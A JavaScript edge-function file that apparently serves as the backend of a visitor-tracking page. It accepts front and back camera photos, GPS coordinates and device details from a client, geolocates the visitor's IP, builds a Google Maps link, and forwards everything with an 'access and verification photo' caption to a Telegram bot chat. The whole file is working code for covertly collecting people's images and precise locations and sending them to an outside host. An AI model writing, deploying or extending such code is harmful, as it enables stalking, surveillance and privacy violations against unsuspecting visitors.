// api/tele-proxy.js
export const config = { runtime: "edge" };

export default async function handler(req) {
  const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
  const THREAD_ID = Number(process.env.TELEGRAM_THREAD_ID);
  if (req.method !== "POST")
    return new Response("Method Not Allowed", { status: 405 });

  try {
    // 1. LẤY THÔNG TIN IP & ĐỊA CHỈ TỪ SERVER
    const userIP =
      req.headers.get("x-forwarded-for")?.split(",")[0] || "Unknown";
let geo = {};

try {
  const geoRes = await fetch(
    `https://freeipapi.com/api/json/${encodeURIComponent(userIP)}`,
    { signal: AbortSignal.timeout(3000) }
  );

  if (!geoRes.ok) {
    throw new Error(`Geo HTTP ${geoRes.status}`);
  }

  geo = await geoRes.json();
} catch (err) {
  console.warn("Geo API lỗi:", err.message);
}

    // 2. NHẬN DỮ LIỆU TỪ CLIENT
    const contentType = req.headers.get("content-type") || "";
    let clientData = {};
    let formData = null;

    if (contentType.includes("multipart/form-data")) {
      formData = await req.formData();
      clientData = JSON.parse(formData.get("clientInfo") || "{}");
    } else {
      clientData = await req.json();
    }

    // ================= XỬ LÝ TỌA ĐỘ & ĐỊA CHỈ =================
    // Dịch quốc gia sang tiếng Việt TRƯỚC (vì address cần dùng)
    const countryVN = (geo.countryName === "Vietnam" || geo.countryName === "Viet Nam")
      ? "Việt Nam"
      : (geo.countryName || "Việt Nam");

    // Mặc định lấy theo IP
    let lat = geo.latitude || "0";
    let lon = geo.longitude || "0";
    let locType = "(IP)";
    let address = `${geo.cityName || "Unknown"}, ${geo.regionName || "Unknown"}, ${countryVN}`;
    let addressSource = "IP";

    // Nếu client có gửi GPS lên thì ưu tiên dùng GPS
    if (clientData.gps_lat && clientData.gps_lon) {
      lat = clientData.gps_lat;
      lon = clientData.gps_lon;
      locType = "(GPS)";
      addressSource = "GPS";

      // Reverse-geocode GPS → địa chỉ thật
      try {
        const rev = await fetch(
          `https://api.bigdatacloud.net/data/reverse-geocode-client?latitude=${lat}&longitude=${lon}&localityLanguage=vi`,
          { signal: AbortSignal.timeout(4000) }
        );
        const r = await rev.json();

        const parts = [
          r.locality || r.city,
          r.principalSubdivision,
          r.countryName === "Vietnam" ? "Việt Nam" : r.countryName
        ].filter(Boolean);

        if (parts.length) {
          address = parts.join(", ");
        }
      } catch (e) {
        console.warn("Reverse geocode lỗi, giữ địa chỉ theo IP:", e.message);
      }
    }

    // Link Google Maps chuẩn
    const mapsLink = `https://www.google.com/maps?q=${lat},${lon}`;

    // 3. KIỂM TRA ĐIỀU KIỆN ẢNH (BẮT BUỘC PHẢI CÓ ẢNH MỚI GỬI)
    const hasFront = formData && formData.has("front");
    const hasBack = formData && formData.has("back");

    if (!hasFront && !hasBack) {
      return new Response(
        JSON.stringify({
          success: false,
          message: "No photo captured, skipped sending.",
        }),
        {
          status: 400,
          headers: { "Content-Type": "application/json" },
        },
      );
    }

    // 4. TẠO CAPTION KHI CÓ ẢNH
    const finalCaption = `
📡 [THÔNG TIN TRUY CẬP & ẢNH XÁC THỰC]

🕒 Thời gian: ${clientData.time || new Date().toLocaleString("vi-VN")}
📱 Thiết bị: ${clientData.device || "Unknown"}
🖥️ Hệ điều hành: ${clientData.os || "Unknown"}
🌍 IP dân cư: ${userIP}
🏢 ISP: ${geo.asName || "VNNIC"}
🏙️ Địa chỉ: ${address} (${addressSource})
🌎 Quốc gia: ${countryVN}
📍 Vĩ độ: ${lat} ${locType}
📍 Kinh độ: ${lon} ${locType}
📌 Google Maps: ${mapsLink}
📸 Camera: ${clientData.camera || "✅ Đã chụp thành công"}

⚠️ Ghi chú: Thông tin có khả năng chưa chính xác 100%.
`.trim();

    // 5. GỬI ĐẾN TELEGRAM (Gửi Album ảnh kèm caption)
    const teleForm = new FormData();
    teleForm.append("chat_id", CHAT_ID);

    const media = [];

    if (hasFront) {
      media.push({
        type: "photo",
        media: "attach://front",
        caption: finalCaption,
      });
      teleForm.append("front", formData.get("front"));
    }

    if (hasBack) {
      media.push({
        type: "photo",
        media: "attach://back",
        caption: !hasFront ? finalCaption : undefined,
      });
      teleForm.append("back", formData.get("back"));
    }
    teleForm.append("message_thread_id", String(THREAD_ID));

    // Nếu chỉ có 1 ảnh → sendPhoto (sendMediaGroup yêu cầu ≥ 2)
    if (media.length === 1) {
      const photoField = hasFront ? "front" : "back";
      // Đổi tên field cho khớp API sendPhoto
      const singleForm = new FormData();
      singleForm.append("chat_id", CHAT_ID);
      singleForm.append("message_thread_id", String(THREAD_ID));
      singleForm.append("caption", finalCaption);
      singleForm.append("photo", teleForm.get(photoField));

      const res = await fetch(
        `https://api.telegram.org/bot${TOKEN}/sendPhoto`,
        { method: "POST", body: singleForm },
      );
     
const result = await res.text();

console.log("TELEGRAM HTTP STATUS:", res.status);

return new Response(result, {
  status: res.status,
  headers: {
    "Content-Type": "application/json"
  }
});

    }

    teleForm.append("media", JSON.stringify(media));

    const res = await fetch(
      `https://api.telegram.org/bot${TOKEN}/sendMediaGroup`,
      {
        method: "POST",
        body: teleForm,
      },
    );

   
const result = await res.text();

console.log("TELEGRAM HTTP STATUS:", res.status);

return new Response(result, {
  status: res.status,
  headers: {
    "Content-Type": "application/json"
  }
});

  } catch (err) {
    console.error("API ERROR:", {
      name: err?.name || "UnknownError",
      message: err?.message || "Unknown error",
      stack: err?.stack || "No stack"
    });

    return Response.json(
      {
        success: false,
        error: "INTERNAL_ERROR"
      },
      { status: 500 }
    );
  }
}
